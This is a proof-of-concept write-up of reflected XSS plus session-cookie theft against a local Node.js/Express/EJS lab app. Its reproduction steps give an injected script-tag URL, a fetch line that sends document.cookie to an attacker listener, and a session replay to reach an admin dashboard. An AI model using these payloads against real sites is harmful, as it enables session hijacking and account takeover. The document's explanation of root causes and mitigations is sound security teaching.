# Session Hijacking via Reflected XSS and Cookie Theft on Node.js Express Server

**Affected Application:** Cookie-Session web application All versions using cookie-session with `httpOnly: false`
**Severity:** High
**Author:** @AdminGhost
**License:** Educational Use Only

**Platforms:** Web
**Vulnerability Types:** Reflected XSS, Session Hijacking, Cookie Theft
**Attack Vector:** Client-side reflected XSS via unsanitized query parameter — GET / with `message` param, then cookie 
**Outcomes:** Session Hijacking, Data Exposure

---

## Executive Summary
An EJS-rendered Node.js/Express app reflects a query parameter unsanitized (`<%- message %>`) and sets its session cookie without `httpOnly`, letting an attacker inject a script that reads `document.cookie` and exfiltrates it to an attacker-controlled server — allowing the stolen admin session to be replayed to hijack the account without ever knowing the password.

## Technical Description
Root cause: reflected XSS from unsanitized output (`<%- message %>` instead of the auto-escaping `<%= message %>`) combined with an insecure cookie configuration (`httpOnly: false`) that lets JavaScript read the session cookie (OWASP A1:2021 - Broken Access Control / A3:2021 - Injection). XSS has been a critical, heavily-abused web vulnerability class for decades, especially for session theft and phishing, and remains highly prevalent in legacy apps or misconfigured modern frameworks. It is common in phishing and session-hijacking campaigns, bypassing authentication, escalating privileges, and exposing sensitive data in ways that can violate GDPR, HIPAA, or PCI-DSS. The secondary vector is social engineering — convincing the admin to click the crafted link; privilege escalation comes from reusing the stolen session to impersonate the authenticated admin, with no persistence mechanism in this PoC (though captured cookies could be stored for later use), and evasion is minimal, relying on loading the payload from an external script source to slip past naive filters. Exploitability is scored 9/10, attack complexity Low, likelihood High given how easy the attack is to automate or script. Known usage includes session-hijacking toolkits and malware; it is a generic, widely-known technique rather than attributed to a specific group, and has remained active since the early 2000s due to persistently poor cookie and output-escaping configurations.

## Prerequisites
- Victim (an authenticated admin) must be logged in and click the malicious link while their session is active
- The application must reflect user input unsanitized (`<%- message %>`) with the session cookie readable by JavaScript (`httpOnly: false`)
- Basic JavaScript/Express knowledge and the ability to host an attacker-controlled server to receive the exfiltrated cookie

## Test Environment
```
Victim server: Node.js + Express + EJS + cookie-session running on `localhost:3000`, rendering `<%- message %>` unsanitized. Attacker server: a custom Node.js listener on `localhost:5000` that receives and logs the exfiltrated cookie.
```

## Environment Setup
Start the victim Express server on `localhost:3000` and the attacker's Node.js listener on `localhost:5000`, then have the admin log in at `http://localhost:3000/`.

## Step-by-Step Reproduction

### Step 01: Deliver the XSS payload
**Action:**
Send the admin a malicious URL: `http://localhost:3000/?message=<script src="http://localhost:5000/stealer.js"></script>`

**Expected Outcome:**
The victim server reflects the payload unsanitized into the rendered page

### Step 02: Exfiltrate the session cookie
**Action:**
When the admin opens the link, the injected script runs `fetch("http://localhost:5000/steal?cookie=" + document.cookie)`, sending the session cookie to the attacker's server.

**Expected Outcome:**
The attacker's server logs the captured cookie, e.g. `session=eyJ1c2VybmFtZSI6ImFkbWluIn0=...`

### Step 03: Replay the stolen session
**Action:**
Set the stolen cookie value in the attacker's browser and navigate to `http://localhost:3000/dashboard`.

**Expected Outcome:**
The attacker gains access to the admin dashboard without ever knowing the admin's password

## Success Indicator
The attacker receives the admin's session cookie on their server and can reuse it to load `/dashboard` as the admin.

## Known Failure Modes
Fails if the session cookie is set `httpOnly`, if the output is HTML-escaped with `<%= message %>` instead of `<%- message %>`, or if a Content-Security-Policy blocks loading external scripts.

## References & Citations
- **[DOCS]** OWASP XSS Prevention Cheat Sheet (https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- **[DOCS]** cookie-session (npm) (https://www.npmjs.com/package/cookie-session)
- **[DOCS]** PayloadsAllTheThings (https://github.com/swisskyrepo/PayloadsAllTheThings)

